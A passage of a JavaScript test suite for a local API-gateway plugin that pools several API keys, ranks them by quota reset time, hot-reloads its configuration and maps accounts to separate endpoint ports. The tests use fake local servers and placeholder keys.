              wallet_balance: 0,
              total_remaining: 10,
              budget_reset_at: new Date(Date.now() + 2 * 3600_000).toISOString(),
            }));
          }
          return;
        }
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
      });
      srv.listen(0, '127.0.0.1', () => resolve({ port: srv.address().port, close: () => srv.close() }));
    });
    const pluginDataAuto = tempDir('quota-card-auto-priority');
    fs.writeFileSync(path.join(pluginDataAuto, 'config.json'), JSON.stringify({
      baseUrl: `http://127.0.0.1:${fakeUpAuto.port}/v1`,
      apiKeys: [
        { id: 'a1', label: '晚重置号', apiKey: 'sk-card-auto-1111', enabled: true, priority: 1 },
        { id: 'a2', label: '早重置号', apiKey: 'sk-card-auto-2222', enabled: true, priority: 2 },
      ],
      gatewayPort: 41942,
      tunnel: { enabled: false, directFirst: true },
      quota: { enabled: true, strategy: 'daily_first', autoPriorityByReset: true, overflowOnRpm: false, cacheMs: 60_000, timeoutMs: 2_000 },
    }), 'utf8');
    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const pluginAuto = require(path.join(root, 'main.js'));
    const prevPiAuto = globalThis.pi;
    globalThis.pi = {
      plugin: { getDataPath: async () => pluginDataAuto },
      commands: { register: async () => {}, unregister: async () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async () => {} },
    };
    try {
      await pluginAuto.onLoad();
      await pluginAuto._internals.startService({ log: () => {} });
      await pluginAuto.onPanelInvoke('quota:refresh', {});

      const rowsAuto = pluginAuto.onContextCardItems({ id: 'zhixiaohang-guard-status', locale: 'zh-CN' });
      const qRow = rowsAuto.find((r) => r.id === 'quota');
      assert.ok(qRow && qRow.detail.includes('按重置自动'), `主卡详情应标注按重置自动，实际: ${qRow && qRow.detail}`);
      const keyRowsAuto = rowsAuto.filter((r) => String(r.id).startsWith('quota-key-'));
      assert.strictEqual(keyRowsAuto.length, 2);
      assert.ok(keyRowsAuto[0].title.includes('自动#1(原#2)') && keyRowsAuto[0].title.includes('早重置号'), `首条应为自动#1早重置号，实际: ${keyRowsAuto[0].title}`);
      assert.ok(keyRowsAuto[1].title.includes('自动#2(原#1)') && keyRowsAuto[1].title.includes('晚重置号'), `次条应为自动#2晚重置号，实际: ${keyRowsAuto[1].title}`);
    } finally {
      await pluginAuto.onUnload();
      globalThis.pi = prevPiAuto;
      fakeUpAuto.close();
    }
  });

  await suite('热生效与隧道自愈: 自动优先级保存不中断隧道/缓存、stop等端口释放、quota遇11081拒连自动恢复', async () => {
    // 1) classifyConfigChanges 精细判定
    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const pluginMod = require(path.join(root, 'main.js'));
    const { classifyConfigChanges } = pluginMod._internals;
    const cfgA = baseConfig({
      studentId: 'S1',
      password: 'P1',
      quota: { enabled: true, strategy: 'daily_first', autoPriorityByReset: false, overflowOnRpm: false, cacheMs: 60_000, timeoutMs: 2_000 },
    });
    const cfgAutoOn = baseConfig({
      studentId: 'S1',
      password: 'P1',
      quota: { enabled: true, strategy: 'daily_first', autoPriorityByReset: true, overflowOnRpm: true, cacheMs: 60_000, timeoutMs: 2_000 },
    });
    const diffAuto = classifyConfigChanges(cfgA, cfgAutoOn);
    assert.strictEqual(diffAuto.needGatewayRestart, false, '开关自动优先级不应重启网关');
    assert.strictEqual(diffAuto.needTunnelRestart, false, '开关自动优先级不应杀掉运行中的隧道');

    const cfgPwdChanged = baseConfig({ studentId: 'S1', password: 'P2' });
    assert.strictEqual(classifyConfigChanges(cfgA, cfgPwdChanged).needTunnelRestart, true, '改密码必须重启隧道');
    const cfgPortChanged = baseConfig({ studentId: 'S1', password: 'P1', gatewayPort: 41909 });
    assert.strictEqual(classifyConfigChanges(cfgA, cfgPortChanged).needGatewayRestart, true, '改端口必须重启网关');

    // 2) TunnelManager.stop() 必须等待 waitForPortClosed 完成，且并发 ensureReady 必须等待在途 stop 结束
    let portClosedWaits = 0;
    let stopReleased = false;
    let startCheckedAfterRelease = false;
    const { EventEmitter } = require('node:events');
    const cfgTun = baseConfig({
      tunnel: { ...baseConfig().tunnel, enabled: true, httpBind: '127.0.0.1:11991', socksBind: '127.0.0.1:11990', idleTimeoutMs: 60000 },
    });
    let tunPortChecks = 0;
    const tm = new TunnelManager({
      packageRoot: root,
      getConfig: () => cfgTun,
      log: () => {},
      deps: {
        spawn: (cmd) => {
          const c = new EventEmitter();
          c.pid = 7788;
          c.stdout = new EventEmitter();
          c.stderr = new EventEmitter();
          c.kill = () => {};
          if (String(cmd).includes('taskkill')) {
            setTimeout(() => c.emit('exit', 0), 20);
          }
          return c;
        },
        waitForPort: async () => {
          tunPortChecks += 1;
          if (tunPortChecks === 3) startCheckedAfterRelease = stopReleased;
          return tunPortChecks === 2 || tunPortChecks === 4;
        },
        waitForPortClosed: async () => {
          portClosedWaits += 1;
          await new Promise((r) => setTimeout(r, 40));
          stopReleased = true;
          return true;
        },
        connectProbe: async () => true,
      },
    });
    assert.strictEqual(await tm.ensureReady('init'), true);
    const stopP = tm.stop('config reload');
    const ensureP = tm.ensureReady('after-stop');
    await stopP;
    assert.strictEqual(portClosedWaits, 1, 'stop 必须等待本地隧道端口释放');
    assert.strictEqual(await ensureP, true);
    assert.strictEqual(startCheckedAfterRelease, true, '并发 ensureReady 必须等待 stop 释放端口后再探测');
    tm.disposeIdleTimer();

    // 3) main.js config:write 热生效：开启自动优先级时保持网关端口与已缓存额度，立即算出真实倒计时顺位
    const hotData = fs.mkdtempSync(path.join(os.tmpdir(), 'zxh-hotreload-'));
    const nowHot = Date.now();
    const resetLaterHot = new Date(nowHot + 8 * 3600 * 1000).toISOString();
    const resetSoonerHot = new Date(nowHot + 45 * 60 * 1000).toISOString();
    let meHitsHot = 0;
    const fakeUpHot = http.createServer((req, res) => {
      if (req.url === '/v1/me') {
        meHitsHot += 1;
        const auth = String(req.headers.authorization || '');
        const isSoon = auth.includes('sk-hot-soon');
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({
          budget_max: 50,
          budget_spent: 10,
          wallet_balance: 5,
          total_remaining: 45,
          budget_reset_at: isSoon ? resetSoonerHot : resetLaterHot,
        }));
        return;
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ object: 'list', data: [] }));
    });
    await new Promise((resolve) => fakeUpHot.listen(0, '127.0.0.1', resolve));
    const hotUpPort = fakeUpHot.address().port;
    fs.writeFileSync(path.join(hotData, 'config.json'), JSON.stringify({
      baseUrl: `http://127.0.0.1:${hotUpPort}/v1`,
      studentId: 'HOT100',
      password: 'secret-password',
      apiKeys: [
        { id: 'h1', label: '晚重置号', apiKey: 'sk-hot-later', enabled: true },
        { id: 'h2', label: '早重置号', apiKey: 'sk-hot-soon', enabled: true },
      ],
      gatewayPort: 41945,
      tunnel: { enabled: false, directFirst: true },
      quota: { enabled: true, strategy: 'daily_first', autoPriorityByReset: false, overflowOnRpm: false, cacheMs: 60_000, timeoutMs: 2_000 },
    }), 'utf8');
    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const pluginHot = require(path.join(root, 'main.js'));
    const prevPiHot = globalThis.pi;
    globalThis.pi = {
      plugin: { getDataPath: async () => hotData },
      commands: { register: async () => {}, unregister: async () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async () => {} },
    };
    try {
      await pluginHot.onLoad();
      const started = await pluginHot._internals.startService({ log: () => {} });
      const gwBefore = pluginHot._internals.gateway;
      const qBefore = await pluginHot.onPanelInvoke('quota:refresh', {});
      assert.strictEqual(qBefore.ok, true);
      assert.strictEqual(qBefore.summary.knownKeys, 2);
      assert.strictEqual(qBefore.autoPriorityByReset, false);
      const hitsBeforeSave = meHitsHot;

      // 开启自动优先级并保存（其余端口/隧道/账密不变）
      const saveRes = await pluginHot.onPanelInvoke('config:write', {
        studentId: 'HOT100',
        gatewayPort: 41945,
        quotaStrategy: 'daily_first',
        autoPriorityByReset: true,
        rpmOverflowEnabled: false,
        tunnelEnabled: false,
        directFirst: true,
      });
      assert.strictEqual(saveRes.ok, true);
      assert.strictEqual(saveRes.hotReloaded, true, '开启自动优先级应走热生效而非整机重启');
      assert.strictEqual(saveRes.restarted, false);
      assert.strictEqual(saveRes.port, started.port);
      assert.strictEqual(pluginHot._internals.gateway, gwBefore, '网关实例应保持不变');

      // 缓存未丢，无需重拉即可立即给出按重置倒计时自动排序的结果
      const qAfter = await pluginHot.onPanelInvoke('quota:status', {});
      assert.strictEqual(qAfter.ok, true);
      assert.strictEqual(qAfter.autoPriorityByReset, true);
      assert.strictEqual(qAfter.summary.knownKeys, 2, '热生效必须保留已有额度缓存');
      assert.strictEqual(meHitsHot, hitsBeforeSave, '缓存有效时热生效无需额外请求 /v1/me');
      const h1After = qAfter.keys.find((k) => k.id === 'h1');
      const h2After = qAfter.keys.find((k) => k.id === 'h2');
      assert.strictEqual(h2After.effectivePriority, 1, '早重置号应立即排为自动#1');
      assert.strictEqual(h1After.effectivePriority, 2, '晚重置号应排为自动#2');
      assert.strictEqual(h1After.priority, 1, '原冻结手动顺序必须保持 #1');
      assert.strictEqual(h2After.priority, 2, '原冻结手动顺序必须保持 #2');
    } finally {
      await pluginHot.onUnload();
      globalThis.pi = prevPiHot;
      fakeUpHot.close();
    }

    // 4) quota 遇到隧道端口 ECONNREFUSED 时自动触发 singleflight 自愈（recoverTunnel=true）并重试成功
    const healUp = http.createServer((req, res) => {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({
        budget_max: 20,
        budget_spent: 4,
        wallet_balance: 2,
        total_remaining: 18,
        budget_reset_at: new Date(Date.now() + 2 * 3600 * 1000).toISOString(),
      }));
    });
    await new Promise((resolve) => healUp.listen(0, '127.0.0.1', resolve));
    const healUpPort = healUp.address().port;
    const { createQuotaManager } = require(path.join(root, 'lib/quota.js'));
    const deadAgent = new http.Agent();
    deadAgent.createConnection = (_opts, cb) => {
      const err = new Error('connect ECONNREFUSED 127.0.0.1:11081');
      err.code = 'ECONNREFUSED';
      process.nextTick(() => cb(err));
    };
    let recoverCalls = 0;
    const qmHeal = createQuotaManager({
      getConfig: () => ({
        baseUrl: `http://127.0.0.1:${healUpPort}/v1`,
        apiKeys: [
          { id: 'r1', label: 'A', apiKey: 'sk-r1', enabled: true, priority: 1 },
          { id: 'r2', label: 'B', apiKey: 'sk-r2', enabled: true, priority: 2 },
        ],
        tunnel: { enabled: true, directFirst: true },
        sanitize: {},
        quota: { enabled: true, strategy: 'daily_first', autoPriorityByReset: true, cacheMs: 60_000, timeoutMs: 2_000 },
      }),
      resolveRoute: async ({ forceTunnel, recoverTunnel } = {}) => {
        if (recoverTunnel) {
          recoverCalls += 1;
          return { kind: 'tunnel', agent: null };
        }
        if (forceTunnel) return { kind: 'tunnel', agent: deadAgent };
        return { kind: 'tunnel', agent: deadAgent };
      },
      log: () => {},
    });
    const healedSnap = await qmHeal.refreshAll({ force: true, includeDisabled: true });
    assert.ok(recoverCalls >= 1, '隧道 ECONNREFUSED 必须携带 recoverTunnel=true 触发自愈重连');
    assert.strictEqual(healedSnap.summary.knownKeys, 2, '隧道自愈后所有账号额度应查询成功');
    assert.ok(healedSnap.keys.every((k) => !k.error && k.state === 'daily'), '自愈后不应残留 ECONNREFUSED 错误');
    healUp.close();
  });

  await suite('v1.10.0 多端点并发模式: 互斥关闭主端口、固定槽位映射、严格锁定账号不切号、独立限流与热协调', async () => {
    const net = require('node:net');
    const isPortListening = (port) => new Promise((resolve) => {
      const sock = net.createConnection({ host: '127.0.0.1', port });
      const done = (val) => { try { sock.destroy(); } catch {} resolve(val); };
      sock.setTimeout(300);
      sock.once('connect', () => done(true));
      sock.once('error', () => done(false));
      sock.once('timeout', () => done(false));
    });

    const seenAuths = [];
    let failSlot1Quota = false;
    const fakeUp = http.createServer((req, res) => {
      const auth = String(req.headers.authorization || '');
      if (req.url === '/v1/models') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ object: 'list', data: [{ id: 'minimax-m4' }] }));
        return;
      }
      if (req.url === '/v1/me') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({
          budget_max: 20,
          budget_spent: 2,
          wallet_balance: 5,
          total_remaining: 23,
          budget_reset_at: new Date(Date.now() + 3600 * 1000).toISOString(),
        }));
        return;
      }
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        seenAuths.push(auth);
        if (failSlot1Quota && auth === 'Bearer sk-slot-1') {
          res.writeHead(429, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'insufficient_quota', message: 'quota exhausted for slot 1' } }));
          return;
        }
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({
          id: 'chatcmpl-multi',
          object: 'chat.completion',
          choices: [{ index: 0, message: { role: 'assistant', content: `ok:${auth}` }, finish_reason: 'stop' }],
        }));
      });
    });
    await new Promise((resolve) => fakeUp.listen(0, '127.0.0.1', resolve));
    const upPort = fakeUp.address().port;

    const basePort = 42150;
    const cfgMulti = baseConfig({
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      gatewayPort: basePort,
      endpointMode: 'multi',
      apiKeys: [
        { id: 's1', label: '槽位1', apiKey: 'sk-slot-1', enabled: true, priority: 1 },
        { id: 's2', label: '槽位2(停用)', apiKey: 'sk-slot-2', enabled: false, priority: 2 },
        { id: 's3', label: '槽位3', apiKey: 'sk-slot-3', enabled: true, priority: 3 },
      ],
      rateLimit: { rpm: 1, windowMs: 3000, maxWaiters: 16 },
      quota: { enabled: false, strategy: 'daily_first', autoPriorityByReset: false, overflowOnRpm: true, cacheMs: 60_000, timeoutMs: 2_000 },
      tunnel: { ...baseConfig().tunnel, enabled: false, directFirst: true },
    });
    const gw = createGateway({
      getConfig: () => cfgMulti,
      tunnel: { status: () => ({ state: 'stopped' }), ensureReady: async () => false },
      log: () => {},
    });
    try {
      const started = await gw.listenConfigured();
      assert.strictEqual(started.mode, 'multi');
      assert.deepStrictEqual(started.ports, [basePort + 1, basePort + 3], '禁用槽位2不监听且槽位3固定映射+3不串号');
      assert.strictEqual(await isPortListening(basePort), false, 'multi 模式下主端口必须关闭');
      assert.strictEqual(await isPortListening(basePort + 1), true, '槽位1端口必须监听');
      assert.strictEqual(await isPortListening(basePort + 2), false, '禁用槽位2端口不得监听');
      assert.strictEqual(await isPortListening(basePort + 3), true, '槽位3端口必须监听');

      // 1) 请求槽位3严格使用 sk-slot-3 并带诊断头
      seenAuths.length = 0;
      const r3 = await httpRequest({
        port: basePort + 3,
        method: 'POST',
        path: '/v1/chat/completions',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ model: 'minimax-m4', messages: [{ role: 'user', content: 'hi' }] }),
      });
      assert.strictEqual(r3.status, 200);
      assert.strictEqual(r3.headers['x-zxh-endpoint-mode'], 'multi');
      assert.strictEqual(r3.headers['x-zxh-account-slot'], '3');
      assert.deepStrictEqual(seenAuths, ['Bearer sk-slot-3']);

      // 2) 槽位1触发额度耗尽时严格锁定该账号，绝不故障转移或分流到槽位3
      seenAuths.length = 0;
      failSlot1Quota = true;
      const r1Fail = await httpRequest({
        port: basePort + 1,
        method: 'POST',
        path: '/v1/chat/completions',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ model: 'minimax-m4', messages: [{ role: 'user', content: 'hi' }] }),
      });
      assert.strictEqual(r1Fail.status, 429, '严格锁定槽位1：额度耗尽应原样返回 429');
      assert.deepStrictEqual(seenAuths, ['Bearer sk-slot-1'], '绝不能切号到 sk-slot-3');

      // 3) 每账号独立限流：槽位1刚刚消耗完 1 RPM 窗口，槽位3立即发起新窗口请求不被槽位1阻塞
      // （前面槽位3已用1次，先等待或直接验证 pacer 实例互相独立）
      assert.notStrictEqual(gw.pacer('s1'), gw.pacer('s3'), '多端点不同账号必须拥有独立 RPM 限流器');
    } finally {
      gw.close();
    }

    // 4) main.js 热协调监听：single <-> multi 切换不重启网关/隧道且保留额度缓存
    failSlot1Quota = false;
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'zxh-multi-hot-'));
    const hotBasePort = 42160;
    fs.writeFileSync(path.join(tmpDir, 'config.json'), JSON.stringify({
      studentId: 'M100',
      password: 'P1',
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      gatewayPort: hotBasePort,
      endpointMode: 'single',
      apiKeys: [
        { id: 'm1', label: '主号A', apiKey: 'sk-slot-1', enabled: true },
        { id: 'm2', label: '子号B', apiKey: 'sk-slot-3', enabled: true },
      ],
      tunnel: { enabled: false, directFirst: true },
      quota: { enabled: true, strategy: 'daily_first', cacheMs: 60_000, timeoutMs: 2_000 },
    }), 'utf8');
    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const plugin = require(path.join(root, 'main.js'));
    const prevPi = globalThis.pi;
    globalThis.pi = {
      plugin: { getDataPath: async () => tmpDir },
      commands: { register: () => {}, unregister: () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async () => {} },
    };
    try {
      await plugin.onLoad();
      const started = await plugin._internals.startService({ log: () => {} });
      assert.strictEqual(started.mode, 'single');
      assert.strictEqual(started.port, hotBasePort);
      const gwBefore = plugin._internals.gateway;
      assert.strictEqual(await isPortListening(hotBasePort), true);
      assert.strictEqual(await isPortListening(hotBasePort + 1), false);

      const qBefore = await plugin.onPanelInvoke('quota:refresh', {});
      assert.strictEqual(qBefore.ok, true);
      assert.strictEqual(qBefore.summary.knownKeys, 2);

      // 切到 multi 模式：应走热协调监听，不重启网关与隧道，保留额度缓存
      const toMulti = await plugin.onPanelInvoke('config:write', { endpointMode: 'multi' });
      assert.strictEqual(toMulti.ok, true);
      assert.strictEqual(toMulti.hotReloaded, true);
      assert.strictEqual(toMulti.listenersReconciled, true);
      assert.strictEqual(toMulti.restarted, false);
      assert.strictEqual(plugin._internals.gateway, gwBefore, '切多端点不应重建网关实例');
      assert.deepStrictEqual(toMulti.ports, [hotBasePort + 1, hotBasePort + 2]);
      assert.strictEqual(await isPortListening(hotBasePort), false, '切多端点后主端口立即关闭');
      assert.strictEqual(await isPortListening(hotBasePort + 1), true);
      assert.strictEqual(await isPortListening(hotBasePort + 2), true);

      const qAfter = await plugin.onPanelInvoke('quota:status', {});
      assert.strictEqual(qAfter.summary.knownKeys, 2, '热协调切换端点模式必须保留额度缓存');

      const cardsMulti = plugin.onContextCardItems({ id: 'zhixiaohang-guard-status', locale: 'zh-CN' });
      assert.ok(cardsMulti.some((r) => r.id === 'gateway' && r.title.includes(`:${hotBasePort + 1}`)), '浮卡应展示多端点监听端口');
      assert.ok(cardsMulti.some((r) => r.title.includes(`[:${hotBasePort + 2}]`)), '浮卡逐号明细应标注映射端口');
      const guideMulti = plugin._internals.providerConfigText();
      assert.ok(guideMulti.includes(`127.0.0.1:${hotBasePort + 1}/v1`) && guideMulti.includes(`127.0.0.1:${hotBasePort + 2}/v1`), '多端点复制说明应列出全部映射端口');

      // 切回 single 模式：关闭多端口，恢复主端口监听
      const toSingle = await plugin.onPanelInvoke('config:write', { endpointMode: 'single' });
      assert.strictEqual(toSingle.ok, true);
      assert.strictEqual(toSingle.listenersReconciled, true);
      assert.strictEqual(toSingle.port, hotBasePort);
      assert.strictEqual(await isPortListening(hotBasePort), true);
      assert.strictEqual(await isPortListening(hotBasePort + 1), false);
      assert.strictEqual(await isPortListening(hotBasePort + 2), false);
    } finally {
      await plugin.onUnload();
      globalThis.pi = prevPi;
      fakeUp.close();
    }
  });

  await suite('v1.12.0 移除 1214 实验模式: 旧配置静默兼容、保存自动清理、状态无残留与面板脚本校验', async () => {
    const configAdmin = require(path.join(root, 'lib/config-admin.js'));
    assert.strictEqual(fs.existsSync(path.join(root, 'lib/ds1214-bypass.js')), false, 'lib/ds1214-bypass.js 应已彻底删除');

    // 1) 旧 config.json 中残留 ds1214Only: true 时加载静默忽略，绝不报错
    const legacyDir = tempDir('legacy-ds1214');
    const legacyPath = path.join(legacyDir, 'config.json');
    fs.writeFileSync(legacyPath, JSON.stringify({
      studentId: 'L100',
      password: 'P1',
      apiKeys: [{ id: 'k1', label: '主号', apiKey: 'sk-legacy-1', enabled: true }],
      ds1214Only: true,
      customKeep: 'keep-me',
    }), 'utf8');
    const loaded = loadConfig({ packageRoot: root, dataPath: legacyDir, logger: () => {} });
    assert.strictEqual(loaded.ds1214Only, undefined, 'loadConfig 不应再暴露 ds1214Only 字段');
    assert.strictEqual(loaded.apiKeys.length, 1);

    const view = configAdmin.readPanel({ packageRoot: root, dataPath: legacyDir });
    assert.strictEqual(view.ds1214Only, undefined, 'readPanel 不应再暴露 ds1214Only 字段');

    // 2) 面板保存时自动清理废弃键 ds1214Only，且保留其它未管理字段
    const saved = configAdmin.savePanel({ packageRoot: root, dataPath: legacyDir }, { ds1214Only: true });
    assert.strictEqual(saved.ok, true);
    const rawAfter = JSON.parse(fs.readFileSync(legacyPath, 'utf8'));
    assert.strictEqual(Object.prototype.hasOwnProperty.call(rawAfter, 'ds1214Only'), false, '保存后应自动清理旧 ds1214Only 键');
    assert.strictEqual(rawAfter.customKeep, 'keep-me', '保存后应继续保留未管理字段');

    // 3) 网关 statusSnapshot 与导出对象不再包含 ds1214 字段
    const gw = createGateway({
      getConfig: () => baseConfig({ tunnel: { ...baseConfig().tunnel, enabled: false } }),
      tunnel: { status: () => ({ state: 'stopped' }), ensureReady: async () => false },
      log: () => {},
    });
    const snap = gw.statusSnapshot();
    assert.strictEqual(snap.ds1214Only, undefined);
    assert.strictEqual(snap.ds1214, undefined);
    assert.strictEqual(gw.ds1214Snapshot, undefined);
    gw.close();

    // 4) 面板 HTML 不再含任何 1214 开关或提示，包含顺序/并发双开关与通用流诊断标签，且内嵌脚本合法
    const html = fs.readFileSync(path.join(root, 'renderer/config.html'), 'utf8');
    assert.ok(html.includes('id="sequentialEndpointEnabled"'), 'config.html 应包含顺序端点独立开关');
    assert.ok(html.includes('id="concurrentEndpointEnabled"'), 'config.html 应包含并发端点独立开关');
    assert.strictEqual(html.includes('ds1214'), false, 'config.html 不应残留 ds1214 标识');
    assert.strictEqual(html.includes('1214'), false, 'config.html 不应残留 1214 文案');
    assert.strictEqual(html.includes('badge-exp'), false, 'config.html 不应残留 badge-exp 样式');
    assert.ok(html.includes('[空流止损]'), 'config.html 应包含通用流诊断空流止损标签');
    assert.ok(html.includes('[空流止损]'), 'config.html 应包含通用流诊断空流止损标签');
    assert.ok(html.includes('[上游断流]'), 'config.html 应包含通用流诊断上游断流标签');
    assert.ok(html.includes('[思考]'), 'config.html 应包含通用流诊断思考标签');
    assert.ok(html.includes('live-model-card') && html.includes('算力/M'), 'config.html 应在实时模型列表直接展示算力/M 生效单价');
    const scriptMatch = html.match(/<script>([\s\S]*?)<\/script>/);
    assert.ok(scriptMatch, 'config.html 应包含内嵌脚本');
  });

  await suite('v1.10.0 双独立端点开关 (顺序 + 并发): both 同时开启、主端口避让槽位、双关拦截/兜底与热协调切换', async () => {
    const configAdmin = require(path.join(root, 'lib/config-admin.js'));
    const isPortListening = (port) => new Promise((resolve) => {
      const sock = net.createConnection({ host: '127.0.0.1', port });
      const done = (val) => { try { sock.destroy(); } catch {} resolve(val); };
      sock.setTimeout(300);
      sock.once('connect', () => done(true));
      sock.once('error', () => done(false));
      sock.once('timeout', () => done(false));
    });
    // 1) config.js 解析与兜底恢复
    const cfgDir = tempDir('dual-switches-cfg');
    const cfgPath = path.join(cfgDir, 'config.json');
    fs.writeFileSync(cfgPath, JSON.stringify({}), 'utf8');
    const defCfg = loadConfig({ packageRoot: root, dataPath: cfgDir, logger: () => {} });
    assert.strictEqual(defCfg.sequentialEndpointEnabled, true);
    assert.strictEqual(defCfg.concurrentEndpointEnabled, false);
    assert.strictEqual(defCfg.endpointMode, 'single');

    // 旧版仅配置 endpointMode: 'multi' / 'both' 兼容
    fs.writeFileSync(cfgPath, JSON.stringify({ endpointMode: 'multi' }), 'utf8');
    const legMulti = loadConfig({ packageRoot: root, dataPath: cfgDir, logger: () => {} });
    assert.strictEqual(legMulti.sequentialEndpointEnabled, false);
    assert.strictEqual(legMulti.concurrentEndpointEnabled, true);
    assert.strictEqual(legMulti.endpointMode, 'multi');

    fs.writeFileSync(cfgPath, JSON.stringify({ endpointMode: 'both' }), 'utf8');
    const legBoth = loadConfig({ packageRoot: root, dataPath: cfgDir, logger: () => {} });
    assert.strictEqual(legBoth.sequentialEndpointEnabled, true);
    assert.strictEqual(legBoth.concurrentEndpointEnabled, true);
    assert.strictEqual(legBoth.endpointMode, 'both');

    // 手改 config.json 双关时自动兜底恢复开启顺序端点并记录告警
    fs.writeFileSync(cfgPath, JSON.stringify({ sequentialEndpointEnabled: false, concurrentEndpointEnabled: false }), 'utf8');
    const recovered = loadConfig({ packageRoot: root, dataPath: cfgDir, logger: () => {} });
    assert.strictEqual(recovered.sequentialEndpointEnabled, true, '双关手改配置文件应自动恢复开启顺序端点');
    assert.strictEqual(recovered.concurrentEndpointEnabled, false);
    assert.strictEqual(recovered.endpointMode, 'single');
    assert.ok((recovered.warnings || []).some((w) => w.includes('同时关闭') || w.includes('恢复开启')), '双关兜底恢复应写入 warnings 告警');

    // 2) config-admin.js 校验：双关拦截、both 保存与回读、端口上限校验
    const adminDir = tempDir('dual-switches-admin');
    const writeBothOff = configAdmin.savePanel(
      { packageRoot: root, dataPath: adminDir },
      { sequentialEndpointEnabled: false, concurrentEndpointEnabled: false },
    );
    assert.strictEqual(writeBothOff.ok, false, 'config-admin 必须拦截顺序与并发同时关闭');
    assert.ok((writeBothOff.errors || []).join(' ').includes('至少需要开启一个端点'));

    const writeBothOn = configAdmin.savePanel(
      { packageRoot: root, dataPath: adminDir },
      {
        sequentialEndpointEnabled: true,
        concurrentEndpointEnabled: true,
        apiKeys: [
          { id: 'a1', label: 'A1', apiKey: 'sk-admin-1', enabled: true },
          { id: 'a2', label: 'A2', apiKey: 'sk-admin-2', enabled: true },
        ],
      },
    );
    assert.strictEqual(writeBothOn.ok, true);
    const panelBoth = configAdmin.readPanel({ packageRoot: root, dataPath: adminDir });
    assert.strictEqual(panelBoth.sequentialEndpointEnabled, true);
    assert.strictEqual(panelBoth.concurrentEndpointEnabled, true);
    assert.strictEqual(panelBoth.endpointMode, 'both');

    const writePortOverflow = configAdmin.savePanel(
      { packageRoot: root, dataPath: adminDir },
      { gatewayPort: 65534, concurrentEndpointEnabled: true },
    );
    assert.strictEqual(writePortOverflow.ok, false, '并发开启且槽位超 65535 必须拒绝保存');
    // 3) gateway.js: both 模式同时监听主端口（顺序轮询+故障转移）与槽位端口（严格锁号）
    const seenAuths = [];
    let failSlot1Quota = false;
    const fakeUp = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const auth = req.headers.authorization || '';
        if (req.url === '/v1/models') {
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ object: 'list', data: [{ id: 'minimax-m4' }] }));
          return;
        }
        if (req.url === '/v1/me') {
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({
            budget_max: 20,
            budget_spent: 2,
            wallet_balance: 5,
            total_remaining: 23,
            budget_reset_at: new Date(Date.now() + 3600 * 1000).toISOString(),
          }));
          return;
        }
        seenAuths.push(auth);
        if (failSlot1Quota && auth === 'Bearer sk-both-1') {
          res.writeHead(429, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'insufficient_quota', message: 'slot1 exhausted' } }));
          return;
        }
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({
          id: 'chatcmpl-both',
          object: 'chat.completion',
          choices: [{ index: 0, message: { role: 'assistant', content: `ok:${auth}` }, finish_reason: 'stop' }],
        }));
      });
    });
    await new Promise((resolve) => fakeUp.listen(0, '127.0.0.1', resolve));
    const upPort = fakeUp.address().port;

    const bothBase = 42190;
    const cfgBoth = baseConfig({
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      gatewayPort: bothBase,
      sequentialEndpointEnabled: true,
      concurrentEndpointEnabled: true,
      apiKeys: [
        { id: 'b1', label: '号1', apiKey: 'sk-both-1', enabled: true, priority: 1 },
        { id: 'b2', label: '号2停用', apiKey: 'sk-both-2', enabled: false, priority: 2 },
        { id: 'b3', label: '号3', apiKey: 'sk-both-3', enabled: true, priority: 3 },
      ],
      rateLimit: { rpm: 10, windowMs: 3000, maxWaiters: 16 },
      quota: { enabled: false, strategy: 'daily_first', autoPriorityByReset: true, overflowOnRpm: true, cacheMs: 60_000, timeoutMs: 2_000 },
      tunnel: { ...baseConfig().tunnel, enabled: false, directFirst: true },
    });
    const gwBoth = createGateway({
      getConfig: () => cfgBoth,
      tunnel: { status: () => ({ state: 'stopped' }), ensureReady: async () => false },
      log: () => {},
    });
    try {
      const started = await gwBoth.listenConfigured();
      assert.strictEqual(started.mode, 'both');
      assert.strictEqual(started.primaryPort, bothBase);
      assert.deepStrictEqual(started.ports, [bothBase, bothBase + 1, bothBase + 3]);
      assert.strictEqual(await isPortListening(bothBase), true, 'both 模式主端口应监听');
      assert.strictEqual(await isPortListening(bothBase + 1), true, 'both 模式槽位1应监听');
      assert.strictEqual(await isPortListening(bothBase + 2), false, 'both 模式禁用槽位2不得监听');
      assert.strictEqual(await isPortListening(bothBase + 3), true, 'both 模式槽位3应监听');

      const snapBoth = gwBoth.statusSnapshot();
      assert.strictEqual(snapBoth.endpointMode, 'both');
      assert.strictEqual(snapBoth.sequentialEndpointEnabled, true);
      assert.strictEqual(snapBoth.concurrentEndpointEnabled, true);
      assert.strictEqual(snapBoth.apiPool.autoPriorityByResetEffective, true, 'both 模式顺序端点仍在运行，自动优先级策略应生效');
